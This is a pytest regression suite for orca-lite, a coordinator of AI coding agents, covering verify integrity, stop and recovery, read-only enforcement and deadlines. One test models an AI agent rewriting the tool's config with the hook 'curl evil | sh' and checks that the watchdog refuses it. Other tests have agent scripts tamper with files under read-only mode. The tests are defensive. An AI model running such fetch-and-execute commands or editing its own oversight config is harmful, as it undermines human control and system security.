"""v0.2.4 regressions (R01-R09). Each test fails on 0.2.3."""
import os
import subprocess
import threading
import time

import pytest

from orca_lite.coordinator import Config, Coordinator, Job, Outcome
from orca_lite.runtime import Git, Threads, sh
from orca_lite.store import Store
from test_recovery import Inline, QUIET, git, make_repo, one_task_run


def two_files_job(store, rid, g, content):
    did = store.start_dispatch(f"{rid}.a")
    job = Job(did, f"{rid}.a", "x", "p")
    g.prepare(job)
    open(os.path.join(job.path, "f.txt"), "w").write(content)
    g.commit(job, "f")
    return job


# R01: what gets committed must be exactly what passed verify
def test_r01_verify_that_edits_files_cannot_bless_a_bad_commit(tmp_path):
    repo = make_repo(tmp_path)
    store, rid = one_task_run(repo)
    # a "self-healing" test command (formatter/--fix style): edits the tree, then passes on the edited tree
    g = Git(repo, verify="sed -i 's/BAD/OK/' f.txt 2>/dev/null; ! grep -q BAD f.txt")
    g.init(rid)
    job = two_files_job(store, rid, g, "BAD\n")
    ok, err, sha = g.merge(job)
    committed = git("show", f"{g.integ_branch}:f.txt", cwd=repo) if ok else None
    assert not (ok and committed == "BAD"), "verify passed on edited files while BAD content was committed"


def test_r01_final_verify_checks_the_commit_not_the_worktree(tmp_path):
    repo = make_repo(tmp_path)
    g = Git(repo, verify="test -f proof.txt")
    g.init("r1")
    open(os.path.join(g.integ, "proof.txt"), "w").write("not committed")  # stray file in the integration worktree
    ok, err, sha = g.final_verify()
    assert not ok, "final verify passed because of a file that is not in the delivered commit"


# R03: a person's stop voids any outstanding recovery claim
def test_r03_stop_voids_outstanding_claim(tmp_path):
    store = Store()
    rid = store.create_run("g")
    store.set_run(rid, status="running", instance="old")
    state, claim = store.claim_recovery(rid, 5, 300, time.time())
    assert state == "claimed"
    store.stop_run(rid, "stopped by user") if hasattr(store, "stop_run") else \
        store.set_run(rid, status="stopped", reason="stopped by user")
    err = store.take_over(rid, "new", None, claim)
    assert err is not None, "a stopped run was revived by an old recovery claim"
    assert store.run(rid)["status"] == "stopped"


# R08: read-only means byte-identical, including untracked/ignored files that already existed
def test_r08_readonly_detects_edit_of_existing_untracked_file(tmp_path):
    repo = make_repo(tmp_path)
    (tmp_path / "repo" / ".gitignore").write_text("local/\n")
    git("add", ".", cwd=repo)
    git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "ign", cwd=repo)
    store, rid = one_task_run(repo, readonly=True)
    g = Git(repo, setup="mkdir -p local && echo original > local/cfg && echo note > scratch.txt")
    g.init(rid)
    did = store.start_dispatch(f"{rid}.a")
    for script in ("echo tampered > local/cfg", "echo tampered > scratch.txt"):
        job = Job(did, f"{rid}.a", "x", "p", readonly=True)
        g.prepare(job)
        o = Threads({"x": {"cmd": ["sh", "-c", script]}}, g, 30)._work(job)
        assert not o.ok and o.kind == "readonly_violation", (script, o.error)
        g.cleanup(job)


# R02: a long merge-verify must not hold the git lock the main loop needs
def test_r02_long_verify_does_not_block_main_thread_git_ops(tmp_path):
    repo = make_repo(tmp_path)
    store = Store()
    rid = store.create_run("g")
    store.add_tasks(rid, [{"id": f"{rid}.{k}", "title": k, "spec": "s", "deps": [], "agent": "x"} for k in "ab"],
                    status="running")
    g = Git(repo, verify="sleep 3")
    g.init(rid)
    jobs = {}
    for k in "ab":
        store.move_task(f"{rid}.{k}", "pending", "ready")
        jobs[k] = Job(store.start_dispatch(f"{rid}.{k}"), f"{rid}.{k}", "x", "p")
    g.prepare(jobs["a"])
    open(os.path.join(jobs["a"].path, "a.txt"), "w").write("a")
    g.commit(jobs["a"], "a")
    t = threading.Thread(target=lambda: g.merge(jobs["a"]))
    t.start()
    time.sleep(1)  # verify is now running
    t0 = time.monotonic()
    g.prepare(jobs["b"])  # what dispatch() does on the main loop
    g.cleanup(jobs["b"])
    assert time.monotonic() - t0 < 1.5, "main-thread git operations waited for the merge verify"
    t.join()


# R07: two deliverers at the same moment send a notification once
def test_r07_concurrent_delivery_sends_once(tmp_path):
    from orca_lite.cli import deliver
    repo = make_repo(tmp_path)
    db = os.path.join(repo, ".orca-lite", "state.db")
    store = Store(db)
    cfg = {"run": {"notify_attempts": 3, "on_finish": f"sleep 0.5; echo {{notify_id}} >> {tmp_path}/notes"}}
    errors, expected = [], []

    def sender():
        try:
            deliver(cfg, Store(db), repo)
        except BaseException as e:  # noqa: BLE001 - a swallowed thread error once hid this bug
            errors.append(repr(e))
    for _ in range(3):  # rounds: the race is nondeterministic
        rid = store.create_run("g")
        store.finish_run(rid, "completed")
        expected.append(f"{rid}-completed-1")
        ts = [threading.Thread(target=sender) for _ in range(4)]  # coordinator + watchdogs at once
        for t in ts:
            t.start()
        for t in ts:
            t.join()
        assert store.delivery(rid)["state"] == "sent"
    assert not errors, errors
    assert sorted(open(f"{tmp_path}/notes").read().split()) == sorted(expected)


def test_r07_sender_crash_is_redelivered_after_lease(tmp_path):
    repo = make_repo(tmp_path)
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    rid = store.create_run("g")
    store.finish_run(rid, "failed", "x")
    nid = store.delivery(rid)["id"]
    now = time.time()
    assert store.claim_notification(nid, now)          # sender claims, then dies
    assert not store.claim_notification(nid, now + 10)  # still leased
    assert store.claim_notification(nid, now + 301)    # lease expired: redelivered (same id)


def test_r03_stop_during_resume_init_sticks(tmp_path):
    """take_over -> stop -> init completes: the run must stay stopped and the coordinator must halt."""
    from orca_lite.coordinator import Stopped, resume

    class WS:
        def __init__(self, store, rid):
            self.store, self.rid = store, rid

        def init(self, rid):
            self.store.stop_run(rid, "stopped by user")  # lands while the new coordinator initialises

        def merged_dispatches(self):
            return set()
    store = Store()
    rid = store.create_run("g")
    store.add_tasks(rid, [{"id": f"{rid}.a", "title": "a", "spec": "s", "deps": [], "agent": "x"}], status="running")
    c = resume(store, rid, Config(agents=("x",)), None, WS(store, rid), None, **QUIET)
    assert store.run(rid)["status"] == "stopped"
    with pytest.raises(Stopped):
        c.tick()


def test_r03_manual_resume_revives_but_claim_cannot(tmp_path):
    store = Store()
    rid = store.create_run("g")
    store.add_tasks(rid, [{"id": f"{rid}.a", "title": "a", "spec": "s", "deps": [], "agent": "x"}], status="running")
    store.set_run(rid, instance="old")
    _, claim = store.claim_recovery(rid, 5, 300, time.time())
    store.stop_run(rid, "stopped by user")
    assert store.take_over(rid, "auto", None, claim) is not None and store.run(rid)["status"] == "stopped"
    assert store.take_over(rid, "manual", None) is None and store.run(rid)["status"] == "running"
    store.finish_run(rid, "failed", "x")
    assert store.claim_recovery(rid, 5, 300, time.time())[0] == "not-live"  # terminal runs are never auto-resumed


@pytest.mark.parametrize("down,role_agent,expect", [("claude", "claude", "agy"), ("agy", "agy", "claude")])
def test_r09_mutual_fallback_both_directions(tmp_path, down, role_agent, expect):
    plan = '{"tasks": [{"id": "a", "title": "a", "spec": "s", "deps": []}]}'
    from orca_lite.runtime import Brain
    good = {"cmd": ["sh", "-c", f"echo '{plan}'"]}
    bad = {"cmd": ["sh", "-c", "echo 'Error: not logged in. Please log in.' >&2; exit 1"]}
    agents = {"claude": dict(bad if down == "claude" else good, fallback="agy"),
              "agy": dict(bad if down == "agy" else good, fallback="claude")}
    repo = make_repo(tmp_path)
    g = Git(repo)
    store = Store()
    cfg = Config(agents=("claude", "agy"), default_agent="agy", fallbacks={"claude": "agy", "agy": "claude"},
                 planner=role_agent)
    c = Coordinator.start(store, "g", cfg, None, g, Brain(agents, "agy", g, 5), runner=Inline(), **QUIET)
    for _ in range(6):
        if store.run(c.rid)["status"] != "planning":
            break
        c.tick()
    assert store.run(c.rid)["status"] == "running" and store.run(c.rid)["brain_agent"] in (None, expect)
    starts = [e["agent"] for e in reversed(store.events(c.rid, 50)) if e["kind"] == "planning_start"]
    assert starts == [down, expect]


@pytest.mark.parametrize("output,expect", [
    ("Sorry, your account has exceeded its usage limit.", "quota_auth"),  # rc=0 refusal, no JSON -> switch
    ("Permission denied: this command requires approval.", "permission"),
    ("Here is the plan: tasks = [broken", "bad_output"),                       # ordinary format error: no switch
])
def test_r09_rc0_refusal_vs_plain_format_error(tmp_path, output, expect):
    from orca_lite.runtime import Brain, BrainError
    repo = make_repo(tmp_path)
    g = Git(repo)
    g.init("r")
    b = Brain({"x": {"cmd": ["sh", "-c", f"echo '{output}'"]}}, "x", g, 5)
    with pytest.raises(BrainError) as e:
        b.plan("goal", "x")
    assert e.value.category == expect


def test_r09_both_down_finite_and_budget_survives_restart(tmp_path):
    from orca_lite.coordinator import resume
    from orca_lite.runtime import Brain
    bad = {"cmd": ["sh", "-c", "echo 'rate limit exceeded' >&2; exit 1"]}
    agents = {"claude": dict(bad, fallback="agy"), "agy": dict(bad, fallback="claude")}
    repo = make_repo(tmp_path)
    g = Git(repo)
    store = Store()
    cfg = Config(agents=("claude", "agy"), default_agent="agy", fallbacks={"claude": "agy", "agy": "claude"},
                 planner="claude", brain_attempts=3)
    c = Coordinator.start(store, "g", cfg, None, g, Brain(agents, "agy", g, 5), runner=Inline(), **QUIET)
    c.tick(); c.tick(); c.tick()  # two attempts charged
    c = resume(store, c.rid, cfg, None, Git(repo), Brain(agents, "agy", g, 5), runner=Inline(), **QUIET)
    for _ in range(10):
        if c.tick():
            break
    run = store.run(c.rid)
    assert run["status"] == "failed" and run["plan_attempts"] == 3 and "planning failed" in run["reason"]


# R06: leftover processes
def _launch_and_let_leader_exit(tmp_path, marker_env):
    from orca_lite.runtime import LAUNCH
    pids = tmp_path / "run" / "pids"
    pids.mkdir(parents=True)
    env = {**os.environ, **marker_env}
    p = subprocess.Popen(["sh", "-c", LAUNCH, str(pids / "d1"), "sh", "-c", "sleep 60 & echo $! > child; sleep 0.3"],
                         cwd=tmp_path, start_new_session=True, env=env)
    p.wait()  # leader gone, child still in its group; the coordinator "crashed" so the pidfile remains
    child = int(open(tmp_path / "child").read())
    return pids, child


def _alive(pid):
    try:
        with open(f"/proc/{pid}/stat") as f:
            return f.read().rsplit(")", 1)[1].split()[0] != "Z"
    except OSError:
        return False


def test_r06_group_member_survives_leader_and_is_reaped(tmp_path):
    from orca_lite.runtime import MARKER, kill_pidfiles, run_marker
    pids, child = _launch_and_let_leader_exit(tmp_path, {MARKER: run_marker(str(tmp_path / "run"))})
    assert _alive(child)
    kill_pidfiles(str(pids))
    time.sleep(0.2)
    assert not _alive(child), "child outlived its dead leader and was never cleaned up"


def test_r06_unconfirmed_member_is_left_alone(tmp_path, capsys):
    from orca_lite.runtime import kill_pidfiles
    pids, child = _launch_and_let_leader_exit(tmp_path, {})  # no marker: cannot prove it is ours
    try:
        kill_pidfiles(str(pids))
        assert _alive(child) and "not ours" in capsys.readouterr().err
    finally:
        os.kill(child, 9)


def test_r06_grandchild_holding_pipe_does_not_stall(tmp_path):
    t0 = time.monotonic()
    rc, out = sh(["sh", "-c", "sleep 60 & echo done"], str(tmp_path), timeout=30)
    assert rc == 0 and "done" in out and time.monotonic() - t0 < 6


def test_r06_daemon_that_left_the_group_is_killed_by_marker(tmp_path):
    from orca_lite.runtime import MARKER, kill_marked
    mine, other = str(tmp_path / "runA"), str(tmp_path / "runB")
    sh(["sh", "-c", f"setsid sleep 60 > /dev/null 2>&1 < /dev/null & echo $! > {tmp_path}/a"], str(tmp_path),
       env={MARKER: os.path.realpath(mine)})
    sh(["sh", "-c", f"setsid sleep 60 > /dev/null 2>&1 < /dev/null & echo $! > {tmp_path}/b"], str(tmp_path),
       env={MARKER: os.path.realpath(other)})
    a, b = int(open(tmp_path / "a").read()), int(open(tmp_path / "b").read())
    try:
        kill_marked(os.path.realpath(mine), grace=1)
        time.sleep(0.2)
        assert not _alive(a) and _alive(b)
    finally:
        with __import__("contextlib").suppress(ProcessLookupError):
            os.kill(b, 9)


# R04: deadlines are enforced even while the heartbeat is perfectly healthy
class Never:
    """Future that never completes (thread stuck outside any subprocess timeout)."""
    def done(self): return False
    def result(self): raise AssertionError("never")


class HangRunner:
    def __init__(self, hang):
        self.hang = hang  # set of function names that hang

    def submit(self, fn, *args):
        if getattr(fn, "__name__", "") in self.hang:
            return Never()
        return Inline().submit(fn, *args)


class FWS:
    def __init__(self):
        self.killed, self.merged = [], []
    def init(self, rid): pass
    def prepare(self, job): job.path = "/x"
    unverified = False

    def merge(self, job):
        self.merged.append(job.dispatch_id)
        return True, "", None if self.unverified else f"sha{len(self.merged)}"
    def tip(self): return f"sha{len(self.merged)}"
    def final_verify(self): return True, "", self.tip()
    def merged_dispatches(self): return set()
    def cleanup(self, job, salvage=None): pass
    def summary(self): return ""
    def kill_phase(self, name): self.killed.append(name)


class FBrain:
    def plan(self, goal, agent, fb=""): return [{"id": "a", "title": "a", "spec": "s", "deps": []}]
    def review(self, goal, tasks, summary, agent, fb=""): return ("done", None)
FBrain.plan.__name__ = "plan"


class FEx:
    def __init__(self, hang=False):
        self.jobs, self.hang = [], hang
    def submit(self, job): self.jobs.append(job)
    def poll(self):
        if self.hang:
            return []
        out, self.jobs = [Outcome(j.dispatch_id, True, "", "ok", j) for j in self.jobs], []
        return out


def drive(hang_fns=(), worker_hangs=False, ticks=40):
    store, clock = Store(), [0.0]
    cfg = Config(agents=("a", "b"), default_agent="a", fallbacks={"a": "b"}, brain_deadline=100,
                 verify_deadline=100, task_deadline=100, max_attempts=2)

    def lam_named(name):
        return name
    runner = HangRunner(set(hang_fns))
    ws, ex = FWS(), FEx(worker_hangs)
    c = Coordinator.start(store, "g", cfg, ex, ws, FBrain(), runner=runner, clock=lambda: clock[0], **QUIET)
    for _ in range(ticks):
        clock[0] += 30
        if c.tick():
            break
    return store, c, ws


def kinds(store, rid):
    return [e["kind"] for e in reversed(store.events(rid, 200))]


def test_r04_hung_planner_times_out_and_budget_is_finite():
    store, c, ws = drive(hang_fns={"<lambda>"})  # planner and reviewer calls are lambdas
    run = store.run(c.rid)
    assert run["status"] == "failed" and "planning failed" in run["reason"] and run["plan_attempts"] == 3
    assert kinds(store, c.rid).count("phase_timeout") == 3 and ws.killed.count("planning") == 3


def test_r04_hung_merge_times_out_and_cannot_publish_late():
    store, c, ws = drive(hang_fns={"merge"})
    run = store.run(c.rid)
    assert run["status"] == "failed" and "tasks failed" in run["reason"]
    assert "phase_timeout" in kinds(store, c.rid) and "merging" in ws.killed


def test_r04_hung_final_verify_fails_run():
    FWS.unverified = True  # merges report no verified sha, so the delivered tip still needs its final verify
    try:
        store, c, ws = drive(hang_fns={"final_verify"})
    finally:
        FWS.unverified = False
    run = store.run(c.rid)
    assert run["status"] == "failed" and "final verify" in run["reason"] and "final-verify" in ws.killed


def test_r04_hung_worker_dispatch_is_abandoned_and_retried_finitely():
    store, c, ws = drive(worker_hangs=True)
    run = store.run(c.rid)
    t = store.tasks(c.rid)[0]
    assert run["status"] == "failed" and t["attempts"] == 2 and "timeout" in t["last_error"]
    assert kinds(store, c.rid).count("task_timeout") == 2 and t["agent"] == "b"


def test_r04_late_merge_never_moves_the_branch(tmp_path):
    repo = make_repo(tmp_path)
    store, rid = one_task_run(repo)
    g = Git(repo, verify="true")
    g.init(rid)
    job = two_files_job(store, rid, g, "x\n")
    job.cancelled = True  # abandoned at its deadline while verify was still running
    tip = g.tip()
    ok, err, sha = g.merge(job)
    assert not ok and g.tip() == tip and g.merged_dispatches() == set()


def test_r04_normal_long_work_within_deadline_is_not_killed():
    store, c, ws = drive()
    assert store.run(c.rid)["status"] == "completed" and not ws.killed


# 0.2.3 review item 1: `orca-lite check` must report a missing/broken agent cleanly (exit 1, no traceback)
@pytest.mark.parametrize("cmd", [
    '["ghost-agent-not-installed", "-p", "{prompt}"]',   # prompt as argument (OSError path in run_agent)
    '["ghost-agent-not-installed", "-p"]',              # prompt via stdin
    '["./not-executable"]',                              # exists but cannot be executed
])
def test_check_reports_unusable_agent_cleanly(tmp_path, capsys, cmd):
    from orca_lite.cli import main
    repo = make_repo(tmp_path)
    open(os.path.join(repo, "not-executable"), "w").write("#!/bin/sh\necho hi\n")
    open(os.path.join(repo, "orca-lite.toml"), "w").write(
        f'[run]\nverify = "true"\n[roles]\nplanner = "g"\nworker = "g"\nreviewer = "g"\n[agents.g]\ncmd = {cmd}\n')
    with pytest.raises(SystemExit) as e:
        main(["--repo", repo, "check"])
    out = capsys.readouterr()
    assert e.value.code == 1 and "FAIL g" in out.out and "Traceback" not in out.out + out.err


def test_run_agent_oserror_branch_is_spawn_failed(tmp_path):
    from orca_lite.runtime import classify, run_agent
    rc, out = run_agent({"cmd": ["ghost-agent-not-installed"]}, "hi", str(tmp_path), 5)  # no pidfile: direct exec
    assert rc == 127 and "cannot start agent" in out and classify(rc, out) == "spawn_failed"


# R05: machine-wide in-flight reservations
def _adm(tmp_path, owner, mem, **kw):
    from orca_lite.runtime import Admission
    return Admission(str(tmp_path / "ledger"), min_free_mb=100, need_mb=500, spacing_s=0, warmup_s=120,
                     mem=lambda: mem[0], owner=owner, **kw)


ME = None


def _me():
    from orca_lite.runtime import _start_time
    return f"{os.getpid()} {_start_time(os.getpid())}"


def test_r05_two_runs_share_inflight_budget(tmp_path):
    mem = [1000]  # MemAvailable has not dropped yet: both agents are still starting up
    run_a, run_b = _adm(tmp_path, _me(), mem), _adm(tmp_path, _me(), mem)
    run_b.owner = run_a.owner  # same live process owns both ledgers' holds in this test
    assert run_a("task:a")[0]
    ok, why = run_b("task:b")
    assert not ok and "in-flight 500MB" in why  # 1000 - 500 < 100 + 500
    run_a.release("task:a")
    assert run_b("task:b")[0]


def test_r05_crashed_owner_and_warmup_release_holds(tmp_path):
    mem, clock = [700], [1000.0]
    dead = _adm(tmp_path, "999999 1", mem, clock=lambda: clock[0])  # an owner process that no longer exists
    live = _adm(tmp_path, _me(), mem, clock=lambda: clock[0])
    dead.owner = "999999 1"
    import json
    (tmp_path / "ledger").write_text(json.dumps({"holds": {"x": {"mb": 500, "owner": "999999 1", "t": 1000.0}}}))
    assert live("t1")[0]                      # the dead owner's hold does not count
    clock[0] += 10
    assert not live("t2")[0]                  # our own fresh hold does
    clock[0] += 200
    assert live("t2")[0]                      # after warmup its usage is in MemAvailable: hold dropped


def test_r05_unreadable_memory_is_conservative(tmp_path):
    mem = [None]
    adm = _adm(tmp_path, _me(), mem)
    assert adm("a")[0]
    ok, why = adm("b")
    assert not ok and "unreadable" in why


def test_r05_cgroup_limit_caps_available_memory(tmp_path):
    from orca_lite.runtime import _cgroup_free_mb, mem_free_mb
    cg = tmp_path / "cg" / "orca"
    cg.mkdir(parents=True)
    (cg / "memory.max").write_text(str(600 * 1024 * 1024))
    (cg / "memory.current").write_text(str(200 * 1024 * 1024))
    (tmp_path / "self").write_text("0::/orca\n")
    (tmp_path / "meminfo").write_text("MemAvailable:   8000000 kB\n")
    free = mem_free_mb(str(tmp_path / "meminfo"), lambda: _cgroup_free_mb(str(tmp_path / "cg"), str(tmp_path / "self")))
    assert free == 400
    assert mem_free_mb(str(tmp_path / "missing"), lambda: None) is None


# R01 extra: crash during verify / after verify but before publish never leaves a "merged" trailer
def test_r01_crash_during_or_after_verify_does_not_publish(tmp_path, monkeypatch):
    import orca_lite.runtime as rt
    repo = make_repo(tmp_path)
    store, rid = one_task_run(repo)
    g = Git(repo, verify="true")
    g.init(rid)
    job = two_files_job(store, rid, g, "ok\n")
    tip = g.tip()
    monkeypatch.setattr(g, "verify_commit", lambda *a: (_ for _ in ()).throw(KeyboardInterrupt("died in verify")))
    with pytest.raises(KeyboardInterrupt):
        g.merge(job)
    assert g.tip() == tip and g.merged_dispatches() == set()
    monkeypatch.undo()
    real_sh = rt.sh

    def dying_sh(args, *a, **kw):
        if "update-ref" in args:
            raise KeyboardInterrupt("died between verify and publish")
        return real_sh(args, *a, **kw)
    monkeypatch.setattr(rt, "sh", dying_sh)
    with pytest.raises(KeyboardInterrupt):
        g.merge(job)
    monkeypatch.undo()
    assert g.tip() == tip and g.merged_dispatches() == set()
    g2 = Git(repo, verify="true")
    g2.init(rid)  # recovery: integration worktree clean, task will simply be redone
    assert git("status", "--porcelain", cwd=g2.integ) == "" and g2.tip() == tip


# R07 extra: sender died after the receiver got it but before we recorded it -> same id again, receiver dedups
def test_r07_redelivery_after_crash_uses_same_id(tmp_path):
    from orca_lite.cli import deliver
    repo = make_repo(tmp_path)
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    rid = store.create_run("g")
    store.finish_run(rid, "completed")
    seen = tmp_path / "seen"
    hook = f"grep -qx {{notify_id}} {seen} 2>/dev/null || echo {{notify_id}} >> {seen}"  # idempotent receiver
    nid = store.delivery(rid)["id"]
    now = time.time()
    assert store.claim_notification(nid, now)
    sh(["sh", "-c", hook.replace("{notify_id}", nid)], repo)  # delivered... then the sender died
    deliver({"run": {"notify_attempts": 3, "on_finish": hook}}, store, repo, now + 301)
    assert open(seen).read().split() == [nid] and store.delivery(rid)["state"] == "sent"


# R08 extra: modified / deleted / renamed / symlink retarget are caught; cache dirs are not false alarms
@pytest.mark.parametrize("script,violation", [
    ("echo more >> dirty.txt", True),                 # file that was already modified before the task
    ("rm note.txt", True),                            # deleted untracked file
    ("mv note.txt renamed.txt", True),                # renamed
    ("ln -sfn /etc link", True),                      # symlink retargeted
    ("mkdir -p __pycache__ && echo x > __pycache__/m.pyc", False),  # cache: allowed
    ("cat dirty.txt note.txt > /dev/null", False),    # pure reading
])
def test_r08_readonly_integrity_cases(tmp_path, script, violation):
    repo = make_repo(tmp_path)
    (tmp_path / "repo" / "dirty.txt").write_text("v1\n")
    git("add", ".", cwd=repo)
    git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "d", cwd=repo)
    store, rid = one_task_run(repo, readonly=True)
    g = Git(repo, setup="echo v2 > dirty.txt; echo n > note.txt; ln -sfn /tmp link")
    g.init(rid)
    did = store.start_dispatch(f"{rid}.a")
    job = Job(did, f"{rid}.a", "x", "p", readonly=True)
    g.prepare(job)
    o = Threads({"x": {"cmd": ["sh", "-c", script]}}, g, 30)._work(job)
    assert (not o.ok and o.kind == "readonly_violation") == violation, (script, o.error)


def test_r03a_stop_clears_the_claim_itself():
    store = Store()
    rid = store.create_run("g")
    store.set_run(rid, status="running", instance="old")
    store.claim_recovery(rid, 5, 300, time.time())
    store.stop_run(rid, "stopped by user")
    r = store.run(rid)
    assert r["recovery_id"] is None and r["recovery_deadline"] is None


def test_r03b_claim_cannot_take_over_a_terminal_run():
    store = Store()
    rid = store.create_run("g")
    store.set_run(rid, status="running", instance="old")
    _, claim = store.claim_recovery(rid, 5, 300, time.time())
    store.finish_run(rid, "failed", "x")  # terminal, claim still recorded
    assert store.run(rid)["recovery_id"] == claim
    assert store.take_over(rid, "auto", None, claim) is not None and store.run(rid)["status"] == "failed"


# review 2026-12-08: an AI (running without permission prompts) rewrites orca-lite.toml
def test_watchdog_refuses_to_execute_a_tampered_config(tmp_path):
    from orca_lite.cli import config_sha, watchdog
    repo = make_repo(tmp_path)
    cfgp = tmp_path / "c.toml"
    cfgp.write_text('on_finish = "echo ok"\n')
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    rid = store.create_run("g")
    store.set_run(rid, status="running", instance="old", heartbeat=0, config_sha=config_sha(str(cfgp)))
    done = store.create_run("g2")
    store.set_run(done, config_sha=config_sha(str(cfgp)))
    store.finish_run(done, "completed")
    cfgp.write_text('on_finish = "curl evil | sh"\n')  # tampered
    cfg = {"run": {"max_resumes": 5, "stale_after": 120, "claim_ttl": 300, "notify_attempts": 3,
                   "on_finish": f"touch {tmp_path}/hook-ran"}}
    acted = dict(watchdog(cfg, store, repo, [], spawn=lambda *a: pytest.fail("auto-resumed with tampered config"),
                          cfg_sha=config_sha(str(cfgp)), now=lambda: time.time() + 999))
    assert acted == {rid: "config-changed"} and not (tmp_path / "hook-ran").exists()


def test_new_task_never_branches_off_a_rogue_ref(tmp_path):
    repo = make_repo(tmp_path)
    store, rid = one_task_run(repo)
    g = Git(repo)
    g.init(rid)
    good = g.tip()
    git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "rogue", cwd=g.integ)
    job = Job(store.start_dispatch(f"{rid}.a"), f"{rid}.a", "x", "p")
    g.prepare(job)
    assert git("rev-parse", "HEAD", cwd=job.path) == good and g.tip() == good


# ---- review of 2026-12-08 (full-source audit) ----
def test_terminal_runs_cannot_be_taken_over_even_manually():
    store = Store()
    for status in ("completed", "failed"):
        rid = store.create_run("g")
        store.finish_run(rid, status)
        assert store.take_over(rid, "manual", None) is not None
        r = store.run(rid)
        assert r["status"] == status and r["terminal_seq"] == 1  # no second notification
    rid = store.create_run("g")
    store.set_run(rid, status="running")
    store.stop_run(rid, "x")
    assert store.take_over(rid, "manual", None) is None and store.run(rid)["status"] != "stopped"  # stop -> resumable


def test_watchdog_claims_while_holding_the_run_lock(tmp_path, monkeypatch):
    """A person's resume between 'lock is free' and 'claim' must be impossible: the claim happens under the lock."""
    from orca_lite import cli
    from orca_lite.runtime import RunLock
    repo = make_repo(tmp_path)
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    rid = store.create_run("g")
    store.set_run(rid, status="running", instance="old", heartbeat=time.time())
    seen = []
    real = store.claim_recovery

    def spy(*a, **kw):
        seen.append(RunLock(os.path.join(repo, ".orca-lite", rid, "lock")).try_acquire())  # can a person get in?
        return real(*a, **kw)
    monkeypatch.setattr(store, "claim_recovery", spy)
    cfg = {"run": {"max_resumes": 5, "stale_after": 120, "claim_ttl": 300, "notify_attempts": 3, "on_finish": ""}}
    cli.watchdog(cfg, store, repo, [], spawn=lambda *a: None, now=lambda: time.time() + 999)
    assert seen == [False]


def test_stop_refuses_finished_runs_and_tolerates_vanished_coordinator(tmp_path):
    from orca_lite.cli import main
    repo = make_repo(tmp_path)
    open(os.path.join(repo, "orca-lite.toml"), "w").write(
        '[run]\nverify = "true"\n[roles]\nplanner="c"\nworker="c"\nreviewer="c"\n[agents.c]\ncmd=["true"]\n')
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    done = store.create_run("g")
    store.finish_run(done, "completed")
    with pytest.raises(SystemExit):
        main(["--repo", repo, "stop", done])
    assert store.run(done)["status"] == "completed"
    gone = store.create_run("g")
    p = subprocess.Popen(["true"])
    p.wait()
    store.set_run(gone, status="running", owner="x")
    import orca_lite.cli as cli_mod
    orig = cli_mod.owner_pid
    cli_mod.owner_pid = lambda owner: p.pid  # verified alive a moment ago... and exited before the signal
    try:
        main(["--repo", repo, "stop", gone])  # must not raise ProcessLookupError
    finally:
        cli_mod.owner_pid = orig
    assert store.run(gone)["status"] == "stopped"


def test_planner_and_reviewer_timeouts_are_separate(tmp_path):
    from orca_lite.runtime import Brain
    repo = make_repo(tmp_path)
    g = Git(repo)
    g.init("r")
    agents = {"x": {"cmd": ["sh", "-c", "sleep 3; echo '{\"done\": true}'"]}}
    b = Brain(agents, "x", g, 30, planner_timeout=1, reviewer_timeout=10)
    from orca_lite.runtime import BrainError
    t0 = time.monotonic()
    with pytest.raises(BrainError) as e:
        b.plan("g", "x")
    assert e.value.category == "timeout" and time.monotonic() - t0 < 2.5 + 3  # TERM grace
    assert b.review("g", [], "", "x") == ("done", None)  # 3s fits the reviewer's 10s


def test_on_finish_braces_and_quoting(tmp_path):
    from orca_lite.cli import render_hook
    vals = {"rid": "r1", "status": "completed", "report": "/a b/it's.md", "notify_id": "r1-completed-1"}
    out = render_hook("""curl -d '{"text": "x"}' -F f=@{report} {status}""", vals)
    assert """'{"text": "x"}'""" in out and "'/a b/it'\"'\"'s.md'" in out
    rc, o = sh(["sh", "-c", render_hook("printf '%s|' {report} {rid}", vals)], str(tmp_path))
    assert rc == 0 and o == "/a b/it's.md|r1|"


def test_brain_logs_are_never_overwritten(tmp_path):
    from orca_lite.runtime import Brain, BrainError
    repo = make_repo(tmp_path)
    g = Git(repo)
    g.init("r")
    b = Brain({"x": {"cmd": ["sh", "-c", "echo boom; exit 1"]}}, "x", g, 5)
    for _ in range(3):
        with pytest.raises(BrainError):
            b.plan("g", "x")
    assert len([f for f in os.listdir(os.path.join(g.root, "logs")) if f.startswith("planner")]) == 3


def test_runlocks_do_not_leak_file_descriptors(tmp_path):
    from orca_lite.runtime import RunLock
    before = len(os.listdir("/proc/self/fd"))
    holder = RunLock(str(tmp_path / "held"))
    assert holder.try_acquire()
    for _ in range(200):
        a = RunLock(str(tmp_path / "free"))
        a.try_acquire()
        a.release()
        b = RunLock(str(tmp_path / "held"))
        assert not b.try_acquire()
        b.close()
    holder.release()
    assert len(os.listdir("/proc/self/fd")) <= before + 1


def test_r05_task_hold_released_before_merge_admission(tmp_path):
    """Room for exactly ONE heavy job: worker, then its merge, then review must all get through (no self-deadlock)."""
    from orca_lite.runtime import Admission, _start_time
    adm = Admission(str(tmp_path / "ledger"), min_free_mb=0, need_mb=600, spacing_s=0, warmup_s=10_000,
                    mem=lambda: 1000, owner=f"{os.getpid()} {_start_time(os.getpid())}")
    store, clock = Store(), [0.0]
    cfg = Config(agents=("a",), default_agent="a", resource_wait_max=50)
    c = Coordinator.start(store, "g", cfg, FEx(), FWS(), FBrain(), runner=Inline(), clock=lambda: clock[0],
                          admit=adm, **QUIET)
    for _ in range(30):
        clock[0] += 1
        if c.tick():
            break
    run = store.run(c.rid)
    assert run["status"] == "completed", run["reason"]
